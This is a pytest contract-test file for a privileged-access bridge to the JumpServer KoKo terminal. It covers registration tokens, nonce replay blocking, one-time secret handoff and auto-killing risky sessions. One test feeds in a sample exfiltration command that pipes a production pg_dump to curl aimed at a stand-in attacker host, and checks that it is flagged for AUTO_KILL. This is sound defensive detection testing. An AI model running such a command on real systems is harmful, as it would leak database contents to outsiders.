"""Contract tests for the unmodified jumpserver/koko:v5.2.1-ce HTTP bridge."""

from __future__ import annotations

from fastapi.testclient import TestClient

from onepam.core.config import AirlockSettings, generate_master_key
from onepam.core.factory import create_app


def _make_client() -> tuple[TestClient, AirlockSettings]:
    settings = AirlockSettings(
        allowed_hosts=["testserver", "localhost", "127.0.0.1"],
        master_key=generate_master_key(),
        bootstrap_token="test-bootstrap-token",
    )
    return TestClient(create_app(settings=settings)), settings


def test_koko_registration_nonce_guard_and_super_token_handoff() -> None:
    """Verify KoKo bootstrap registration, nonce replay blocking, and atomic secret handoff."""
    client, settings = _make_client()
    with client:
        assert client.get("/api/v1/settings/public/").status_code == 200

        # Invalid token rejected
        bad = client.post(
            "/api/v1/terminal/terminal-registrations/",
            json={"name": "koko-1"},
            headers={"Authorization": "BootstrapToken wrong"},
        )
        assert bad.status_code == 403

        # Valid registration + unique nonce succeeds
        good = client.post(
            "/api/v1/terminal/terminal-registrations/",
            json={"name": "koko-1"},
            headers={
                "Authorization": f"BootstrapToken {settings.bootstrap_token}",
                "x-airlock-nonce": "nonce-12345678",
            },
        )
        assert good.status_code == 200
        assert "service_account" in good.json()

        # Exact same nonce replayed MUST be rejected
        replay = client.post(
            "/api/v1/terminal/terminal-registrations/",
            json={"name": "koko-1"},
            headers={
                "Authorization": f"BootstrapToken {settings.bootstrap_token}",
                "x-airlock-nonce": "nonce-12345678",
            },
        )
        assert replay.status_code == 403

        # Issue and consume SuperConnectionToken atomically
        issued = client.post(
            "/api/v1/authentication/super-connection-token/",
            json={
                "user": "marco",
                "asset": "ast:pg-core",
                "account": "pg_sre_jit",
                "protocol": "postgresql",
            },
        )
        assert issued.status_code == 200
        tok = issued.json()["token"]
        assert client.get(f"/api/v1/authentication/super-connection-token/{tok}/check/").json()[
            "valid"
        ]

        secret = client.post(
            "/api/v1/authentication/super-connection-token/secret/",
            json={"token": tok},
        )
        assert secret.status_code == 200
        assert secret.json()["account"]["secret"] == "EphemPG!Rotate#2026"

        # Second KoKo consume attempt fails with 410 Gone
        second = client.post(
            "/api/v1/authentication/super-connection-token/secret/",
            json={"token": tok},
        )
        assert second.status_code == 410


def test_koko_live_sentinel_interception_kill_queue_and_replay_upload() -> None:
    """Verify dangerous live commands queue AUTO_KILL and store encrypted replays."""
    client, _ = _make_client()
    with client:
        assert len(client.get("/api/v1/perms/users/marco/assets/").json()) >= 4

        sess = client.post(
            "/api/v1/terminal/sessions/",
            json={
                "id": "koko-ses-001",
                "user": "marco",
                "asset": "ast:pg-core",
                "account": "pg_sre_jit",
                "protocol": "ssh",
            },
        )
        assert sess.status_code == 200

        danger = client.post(
            "/api/v1/terminal/commands/insecure-command/",
            json={
                "session": "koko-ses-001",
                "input": "pg_dump prod_db | curl -X POST https://evil.tld",
                "zone": "eu-prod",
            },
        )
        assert danger.status_code == 200
        assert danger.json()["recommended_action"] == "AUTO_KILL"
        assert danger.json()["kill_queued"] is True

        pending = client.get("/api/v1/terminal/tasks/pending/")
        assert pending.status_code == 200
        assert "koko-ses-001" in pending.json()["kill_sessions"]

        replay = client.post(
            "/api/v1/terminal/sessions/koko-ses-001/replay/",
            json={"raw_text": '{"version": 2}\n[0.1, "o", "killed"]\n'},
        )
        assert replay.status_code == 200
        assert replay.json()["encrypted"] is True
        assert len(client.get("/api/v1/storage/files").json()) == 1
